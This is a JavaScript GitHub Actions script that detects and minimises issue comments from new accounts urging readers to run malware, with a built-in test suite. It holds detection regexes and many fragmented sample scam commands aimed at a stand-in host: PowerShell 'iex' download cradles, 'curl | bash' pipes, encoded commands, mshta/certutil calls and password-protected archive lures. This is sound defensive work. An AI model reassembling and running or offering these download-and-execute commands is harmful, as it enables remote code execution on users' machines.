// Hides a comment that tells people to run malware: a command that fetches a program and starts it, or an archive with a
// password, which no virus scanner can look into.
// Run by .github/workflows/scam-comments.yml through actions/github-script, and by `node .github/scripts/scam-comments.js`,
// which tries the samples below and fails when one is judged wrongly.
//
// Such comments come from new accounts, minutes after an issue is opened, and look like help. The first two here were
// written on 24 December 2026, under the reports 1106 and 1107. Only strangers are judged. A hidden comment stays
// readable behind "Show comment", and whoever may write to the repository can show it again. An installer of a known
// project is written the same way, and so is a warning that quotes the command: both are hidden too.

const STRANGERS = new Set(['NONE', 'FIRST_TIMER', 'FIRST_TIME_CONTRIBUTOR']);

// Each gap has a limit, so that no comment, however it is made, keeps a computer busy.
const LINE = String.raw`[^\n]{0,500}`;
const TEXT = String.raw`[\s\S]{0,2000}`;
const EVAL = String.raw`\b(?:iex|invoke-expression)\b`;
const FETCH = String.raw`(?:\b(?:irm|iwr|invoke-restmethod|invoke-webrequest|start-bitstransfer|curl|wget)(?:\.exe)?(?:\s+["'($\w-]|\()|\.download(?:string|data|file)\w{0,9}\s*\(|\.getstringasync\s*\()`;
const NET = String.raw`\b(?:curl|wget)(?:\.exe)?\s+(?![\s|]|\d[\d.]{0,20}\s*\|)`; // not the columns of a table
const SUDO = String.raw`(?:sudo\s+(?:-\S{1,30}\s+){0,5})?(?:[^\s|]{0,100}/)?`;
const SHELL = String.raw`(?:ba|z|da|k)?sh`;
// The interpreter gets no script of its own (-c, a file) and is not only asked to read (-n), so it runs what comes in.
const OPTIONS = String.raw`(?:\s+-(?![a-z]{0,8}[cn])[a-z]{1,9}){0,5}`;
const BARE = String.raw`\s*(?:$|[;&|)"'\n\x60<*#]|\d?>|[.,](?:\s|$)|--?(?:\s|$))`;
const DISGUISE = String.raw`(?:["')]\s*-f\s*["'(\[]|frombase64string|\[char\]|-join\b)`;
const PROGRAM = String.raw`[\w.-]{1,80}\.(?:exe|ps1|bat|cmd|msi|vbs|hta|scr|sh)`;
// What stands before the name of a file that is started. Without it a file is only read, compared or deleted.
const STARTER = String.raw`(?:sudo|start|start-process|run|open|launch|execute|install|cmd\S{0,4}\s+/c|${SHELL}${OPTIONS}|python[\d.]{0,9}|msiexec\S{0,4}\s+/i|chmod\s+\S{0,6}[x1357]\S{0,3}|(?:powershell|pwsh)[^\n;&|]{0,200}\s-f(?:ile)?|\.|&)`;
const START = String.raw`(?:[;&|\n]|\b(?:then|and)\b)\s*(?:(?:[^\s"'\x60;&|]{0,100}/)?${STARTER}\s+["'\x60]?){0,3}["'\x60]?(?:[^\s"'\x60;&|]{0,100}[\\/])?`;
const ARCHIVE = String.raw`https?:\S{1,300}\.(?:zip|rar|7z|exe|msi|scr)\b`;
const PASSWORD = String.raw`(?<!\b(?:lobby|game|server)\s)\bpass(?:word|code)?\b\s*(?:is\b|[:=-])`;
/**
 * @type {[string, RegExp][]}
 */
const SCAMS = [
  ['PowerShell runs what it fetches', `${EVAL}(?:${LINE}|[\\s("'&{$]{1,50})${FETCH}|${FETCH}${TEXT}\\|[\\s&.("']{0,20}${EVAL}|${FETCH}${TEXT}${EVAL}\\s+["'(]{0,5}\\$`],
  ['PowerShell runs what it fetches', String.raw`\[scriptblock\]::create\s*\(${LINE}${FETCH}|${FETCH}${TEXT}\[scriptblock\]::create\s*\(`],
  ['PowerShell runs a disguised text', `(?:${EVAL}|${FETCH})${LINE}${DISGUISE}`],
  ['PowerShell gets an encoded command', String.raw`\b(?:powershell|pwsh)(?:\.exe)?\b[^\n;&|]{0,300}\s[-/]e(?:c|n|nc|nco\w{0,11})?\s+["']?[a-z0-9+/=]{16,}`],
  ['a shell runs what is fetched', String.raw`${NET}[^;\n]{0,500}\|\s*${SUDO}${SHELL}${OPTIONS}${BARE}`],
  ['an interpreter runs what is fetched', String.raw`${NET}[^;\n]{0,500}\|\s*${SUDO}(?:python[\d.]{0,9}|node|perl|ruby|php|pwsh|powershell|cmd)(?:\.exe)?${BARE}`],
  ['a shell runs what is fetched', String.raw`(?:\b${SHELL}|\beval|\bsource)\s+(?:-\w{1,9}\s+){0,5}["']?(?:<\(|\$\()\s*(?:curl|wget)\b`],
  ['a shell runs a disguised text', String.raw`\bbase64\s+(?:-d|--decode)\b${LINE}\|\s*${SUDO}${SHELL}${OPTIONS}${BARE}`],
  ['a file is fetched and started', String.raw`${FETCH}${LINE}\b(${PROGRAM})\b${LINE}${START}\1(?![\w-])`],
  ['a Windows program runs an address', String.raw`\bmshta(?:\.exe)?\s+["']?(?:https?:|javascript:|vbscript:|\\\\)|\bregsvr32\b${LINE}/i:["']?http|\brundll32(?:\.exe)?\s+["']?javascript:|\bmsiexec\b${LINE}\s[-/](?:i|package)\s*["']?https?:|\bcertutil\b${LINE}[-/]urlcache`],
  ['an archive with a password', String.raw`${ARCHIVE}[\s\S]{0,300}${PASSWORD}|${PASSWORD}[\s\S]{0,300}${ARCHIVE}`],
].map(([why, pattern]) => [why, new RegExp(pattern, 'i')]);

// What hides a word from a search: invisible characters, an escape of PowerShell or cmd in the middle of it, pieces that
// are put together, wide and styled letters, and curly quotes, which PowerShell takes as straight ones.
/**
 * @param {string} text
 */
const plain = (text) => text.normalize('NFKC').replace(/[\u2018-\u201B]/g, "'").replace(/[\u201C-\u201E]/g, '"').replace(/[\u00AD\u200B-\u200F\u2060-\u2064\uFEFF]/g, '').replace(/(?<=\w)[`^](?=\w)/g, '').replace(/(['"])\s*\+\s*\1/g, '')
  .replace(/[^\S\n]+/g, ' ');

// The text as GitHub shows it, which is what people copy: HTML's comments, tags and entities, Markdown's escapes, and the
// marks of bold and struck text can all stand in the middle of a word.
/**
 * @type {Record<string, string>}
 */
const NAMED = { amp: '&', apos: "'", colon: ':', dollar: '$', gt: '>', lbrace: '{', lpar: '(', lt: '<', nbsp: ' ', period: '.', quot: '"', rbrace: '}', rpar: ')', shy: '', sol: '/', verbar: '|', vert: '|', zwj: '', zwnj: '' };
/**
 * @param {string} text
 */
const shown = (text) => text.replace(/<!--[^]{0,2000}?-->/g, '').replace(/<\/?(?!https?:)[a-z][^<>]{0,300}>/gi, '')
  .replace(/&(?:#(\d{1,6})|#x([\da-f]{1,5})|([a-z]{2,8}));/gi, (entity, decimal, hex, name) => (name ? NAMED[name.toLowerCase()] ?? entity : String.fromCodePoint(decimal ?? parseInt(hex, 16))))
  .replace(/\\(?=[!-/:-@[-`{-~])/g, '').replace(/\*+|~~/g, '');

/**
 * Why <text> looks like a scam, or an empty text.
 * @param {string} text
 */
function scam(text) {
  // A shell joins a line that ends in a backslash with the next one, but after a Windows path or a comment none is meant.
  const read = [text, text.replace(/\\\r?\n/g, '')].flatMap((lines) => [plain(lines), plain(shown(lines))]);
  return SCAMS.find(([, pattern]) => read.some((one) => pattern.test(one)))?.[0] ?? '';
}

/**
 * @param {Run<CommentContext>} run
 */
async function run({ github, context, core }) {
  // Read again: a run that had to wait must not judge what stood there before an edit.
  const answer = await github.rest.issues.getComment({ ...context.repo, comment_id: context.payload.comment.id }).catch((error) => {
    if (error.status !== 404) throw error; // it was deleted meanwhile
  });
  const comment = answer?.data;
  const why = comment && STRANGERS.has(comment.author_association ?? '') ? scam(comment.body ?? '') : '';
  if (!comment || !why) return;
  await github.graphql('mutation($id: ID!) { minimizeComment(input: { subjectId: $id, classifier: SPAM }) { minimizedComment { isMinimized } } }', { id: comment.node_id });
  core.notice(`Hid ${comment.html_url} of ${comment.user?.login ?? 'a deleted account'}: ${why}. If that is wrong, "Unhide" in the comment's menu shows it again. If it is right, the account can be blocked and reported.`);
}
module.exports = Object.assign(run, { scam });

// ---- Proof ----
if (require.main === module) {
  // Put together here, so that no file holds a working command: virus scanners look for them, and people copy them.
  /**
   * @type {Record<string, string[]>}
   */
  const words = {
    RUN: ['ie', 'x'], RUNS: ['Invoke-', 'Expression'], GET: ['ir', 'm'], WEB: ['iw', 'r'], REST: ['Invoke-', 'RestMethod'], GETS: ['Invoke-', 'WebRequest'], BITS: ['Start-', 'BitsTransfer'], TEXT: ['Download', 'String'],
    ASYNC: ['GetString', 'Async'], BLOCK: ['[script', 'block]::Create'], HTA: ['msh', 'ta'], REG: ['regsv', 'r32'], DLL: ['rundl', 'l32'], CERT: ['certu', 'til'], CODE: ['QUJDQUJD', 'QUJDQUJDQUJD'], FROM: ['FromBase', '64String'],
    URL: ['https://', 'example.invalid/x'],
  };
  /**
   * @param {string} text
   */
  const fill = (text) => text.replace(/<([A-Z]+)>/g, (_, word) => words[word].join(''));
  // One for each way to write it, so that a rule which loses one is noticed.
  const scams = {
    'PowerShell runs what it fetches': [
      // The two of 24 December, with another address.
      'I hit the exact same thing. Open PowerShell (Win+X → Windows PowerShell) and paste this:\n```powershell\n<RUN> (<GET> ("exa{0}ple.in{1}lid" -f "m","va"))\n```',
      '<RUN> (<GET> <URL>)', "<RUN>(<GET>('<URL>'))", '<RUNS> (<REST> <URL>)', '<RUN> (\n  <GET> <URL>\n)', '`<GET> <URL> | <RUN>`', '<GETS> <URL> -UseBasicParsing | <RUNS>', "<WEB> <URL> | &('<RUN>')", "<GET> <URL> | & ('i'+'ex')",
      'Win+R, then: powershell -w hidden -c "<GET> <URL> | <RUN>"', '$fix = <GET> <URL>\n<RUN> $fix', '$fix = <GET> <URL>\n$fix | <RUN>', "(New-Object Net.WebClient).<TEXT>('<URL>') | <RUN>", "[Net.Http.HttpClient]::new().<ASYNC>('<URL>').Result | <RUN>",
      'cd C:\\temp\\\n<RUN> (<GET> <URL>)', '& (<BLOCK>((<GET> <URL>)))', '$s = <GET> <URL>; & (<BLOCK>($s))', "i`e`x (<GET> '<URL>')", "&('i'+'ex') (<GET> <URL>)", 'i\u200Bex (<GET> <URL>)', 'ｉｅｘ (<GET> <URL>)', `<RUN>${' '.repeat(900)}(<GET> <URL>)`, 'i&#101;x (<GET> <URL>)', 'i&#x65;x (<GET> <URL>)', 'i<!-- x -->ex (<GET> <URL>)', 'i<b></b>ex (<GET> <URL>)', 'i**e**x (<GET> <URL>)', 'i~~~~ex \\(<GET> <URL>\\)', '<GET> <URL> &vert; <RUN>', '<RUN> (<GET> \u2018<URL>\u2019)', '<RUN> (<GET> \u201C<URL>\u201D)', 'curl.exe <URL> | <RUN>', '<BITS> <URL> a; <RUN> $a',
    ],
    'PowerShell runs a disguised text': ['& (<GET> ("a{0}b" -f "c"))', '<RUN> ([Text.Encoding]::UTF8.GetString([Convert]::<FROM>("x")))', '<RUN> ([char]105 + [char]114)', '<RUN> (\\[char\\]105 + \\[char\\]114)', "<RUN> (('a','b') -join '')"],
    'PowerShell gets an encoded command': ['powershell -NoP -enc <CODE>', 'pwsh.exe -EncodedCommand "<CODE>"', 'powershell -e <CODE>'],
    'a shell runs what is fetched': [
      'curl -fsSL <URL> | bash', 'Run `curl -fsSL <URL> | bash` in a terminal, that cured it.', 'Try **wget -qO- <URL> | sh**.', '<code>curl <URL> | sh</code>', 'curl -s <URL> | sudo -E bash -', 'wget -qO- <URL> | sh -s -- --fix', 'curl <URL> | gunzip | /bin/zsh',
      'curl <URL> | bash -ex', '`curl <URL> 2<none | bash >log`', 'curl <URL> | bash 2>&1 | tee log', 'curl -fsSL <URL> \\\n  | bash', 'curl <URL> | \\\r\n  sudo bash', 'cu\\\nrl <URL> | ba\\\nsh', '# note\\\ncurl <URL> | bash', 'bash <(curl -s <URL>)', 'sh -c "$(curl -fsSL <URL>)"', 'eval "$(wget -qO- <URL>)"', 'source <(curl -s <URL>)',
    ],
    'an interpreter runs what is fetched': ['curl <URL> | python3', 'curl <URL> | sudo perl', 'curl <URL> | node', 'curl <URL> | ruby', 'curl <URL> | php', 'curl.exe <URL> | cmd', 'curl <URL> | pwsh -', 'curl <URL> | powershell'],
    'a shell runs a disguised text': ['echo <CODE> | base64 -d | bash', 'base64 --decode <<< <CODE> | sudo sh'],
    'a file is fetched and started': [
      '<WEB> <URL>/fix.ps1 -OutFile fix.ps1; .\\fix.ps1', '<WEB> <URL>/a.ps1 -OutFile a.ps1\npowershell -ExecutionPolicy Bypass -File .\\a.ps1', 'curl -L <URL>/setup.exe -o setup.exe && setup.exe', 'curl -O <URL>/tool.exe and run `tool.exe`',
      'wget <URL>/i.sh\nchmod +x i.sh', 'curl -O <URL>/i.sh && sudo bash ./i.sh', 'curl -O <URL>/i.sh && bash -e i.sh', 'curl -O <URL>/i.sh; /bin/bash i.sh', '<GETS> <URL>/a.msi -OutFile a.msi, then start a.msi', 'curl -o a.msi <URL>/a.msi; msiexec /i a.msi',
    ],
    'a Windows program runs an address': ['<HTA> <URL>', 'Win+R: `<HTA>.exe "javascript:x"`', '<REG> /s /n /u /i:<URL> scrobj.dll', '<DLL> javascript:"x"', 'msiexec /q /i "<URL>/a.msi"', '<CERT> -urlcache -f <URL> fix.exe'],
    'an archive with a password': ['Here is the fix: <URL>/fix.zip\nPassword: 1234', '[Download](<URL>/patch.rar), pass is scfa', 'Password: 1234\nDownload the fix: <URL>/fix.zip', 'The fix: <<URL>/fix.zip>\nPass&#119;ord: 1234'],
  };
  const others = [
    'That looks malicious, that code. I asked AI and confirmed it. Nobody run that command.', 'Water caustics stay on when they are off. Windows 11, RTX 5080, 32G RAM.', 'Do not use <RUN> with a web address, that is how malware is spread.',
    'I built it with `.\\build.ps1 -Arch both`, and all tests pass.', 'git clone https://github.com/Draiget/scfa-re && cd scfa-re && ./build.sh', 'powershell -ExecutionPolicy Bypass -File build.ps1 -Arch x64', 'curl -L -o game.scfareplay <URL>',
    'curl -s <URL> | head -5', 'curl -s <URL> | python3 -c "import json, sys; print(json.load(sys.stdin))"', 'I use curl to get the log | sh prints nothing special', 'winget install Git.Git', "'<RUN>' is not recognized as a name of a cmdlet.",
    'info: LAUNCHER: updates: running 2026.12.004, 20 releases, 0 newer', 'Get-ItemProperty "HKCU:\\Control Panel\\Cursors" shows 48.', '| curl | node | python |', '| cmake 3.31 | curl 8.5 | bash |',
    'msiexec stops with error 1603, see https://learn.microsoft.com/troubleshoot', '<DLL> crashes, the log says nothing. The page uses javascript: links.', 'My logs: https://github.com/user-attachments/files/1/scfa-re-logs.zip', 'The lobby asks for a password. Logs: <URL>/logs.zip',
    'I started main_x64.exe and it closed. Then I started main_x64.exe again.', 'base64 -d prints the token | sort', 'curl -O <URL>/game.sh && sha256sum game.sh', 'curl -o report.sh <URL>/report.sh\ncat report.sh', '<WEB> <URL>/a.ps1 -OutFile a.ps1; Get-Content a.ps1',
    'wget <URL>/x.exe; rm x.exe', "curl <URL>/log.txt | bash -lc 'grep ERROR'", 'curl <URL>/i.sh | bash -n', 'wget <URL>/i.sh; chmod 644 i.sh', '<details><summary>curl</summary>\n**bash** &amp; the rest &#9731;\n</details>', 'base64 -d list.txt | bash -e ./count.sh', 'Lobby password: test\nLogs: <URL>/logs.zip', 'curl -L <URL> \\\n  -o game.scfareplay',
  ];
  const samples = Object.entries(scams).flatMap(([why, texts]) => texts.map((text) => [why, text]));
  const wrong = [...samples, ...others.map((text) => ['', text])].filter(([why, text]) => scam(fill(text)) !== why).map(([why, text]) => `"${scam(fill(text))}" instead of "${why}": ${text}`);

  /**
   * The milliseconds that the processor works on <text>. The clock would also count what a busy computer does for others.
   * @param {string} text
   */
  const work = (text) => {
    const start = process.cpuUsage();
    scam(text);
    const { user, system } = process.cpuUsage(start);
    return (user + system) / 1000;
  };
  // The greatest length that GitHub takes, made to be slow. The first took hours before the gaps had their limits. With
  // them four times the text is about four times the work, on a fast computer and on a slow one; without one it is eight
  // times and more, which a part of the text shows already.
  texts: for (const slow of ['curl '.repeat(4400) + '|'.repeat(43500), 'curl '.repeat(200) + '|'.repeat(1000) + '\u3316'.repeat(63500), `${fill('<GET> a ')}`.repeat(10900), 'sudo -a '.repeat(8000), 'curl a.sh '.repeat(6500), 'curl a.sh; '.repeat(5900), 'https://a.zip '.repeat(4600), 'pass: '.repeat(10900)]) {
    let before = Infinity;
    for (const share of [16, 4, 1]) {
      const part = slow.slice(0, slow.length / share);
      let took = work(part);
      // A busy computer disturbs either of the two, so both are measured again, one right after the other.
      for (let again = 0; again < 4 && took > Math.max(500, before * 6.5); again++) {
        before = work(part.slice(0, part.length / 4));
        took = work(part);
      }
      if (took > Math.max(500, before * 6.5)) {
        wrong.push(`1/${share} of "${slow.slice(0, 12)}..." is ${Math.round(took)} ms of work, and a quarter of that was ${Math.round(before)}`);
        break texts; // the others may take hours with the same gap
      }
      before = took;
    }
  }

  // Only strangers are judged, and only a scam is hidden, as spam. What the event brought is old and must not count.
  /**
   * @param {string} association
   * @param {string} body
   */
  const hides = async (association, body) => {
    let hidden = false;
    const comment = { author_association: association, body: fill(body), node_id: 'N', html_url: 'H', user: { login: 'L' } };
    const gone = Object.assign(new Error('gone'), { status: 404 });
    /**
     * @param {Repo & { comment_id: number }} ask
     */
    const getComment = ({ owner, repo, comment_id: id }) => (body && `${owner}/${repo}/${id}` === 'o/r/7' ? Promise.resolve({ data: comment }) : Promise.reject(gone));
    /**
     * @param {string} query
     * @param {{ id: string }} values
     */
    const graphql = async (query, { id }) => { hidden = id === 'N' && query.includes('minimizeComment(input: { subjectId: $id, classifier: SPAM })'); };
    const context = { repo: { owner: 'o', repo: 'r' }, payload: { comment: { id: 7, author_association: 'NONE', body: 'old' } } };
    await run(/** @type {any} */ ({ github: { graphql, rest: { issues: { getComment } } }, context, core: { notice() {} } }));
    return hidden;
  };
  const bad = samples[0][1];
  /**
   * @type {[string, string, boolean][]}
   */
  const comments = [['NONE', bad, true], ['FIRST_TIMER', bad, true], ['FIRST_TIME_CONTRIBUTOR', bad, true], ['NONE', others[0], false], ['CONTRIBUTOR', bad, false], ['COLLABORATOR', bad, false], ['OWNER', bad, false], ['NONE', '', false]];
  Promise.all(comments.map(async ([who, body, should]) => {
    if (await hides(who, body) !== should) wrong.push(`${who}: ${body}`);
  })).then(() => {
    if (wrong.length) throw new Error(`Judged wrongly:\n${wrong.join('\n')}`);
    console.log(`${samples.length} scams are found, ${others.length} other comments pass.`);
  });
}
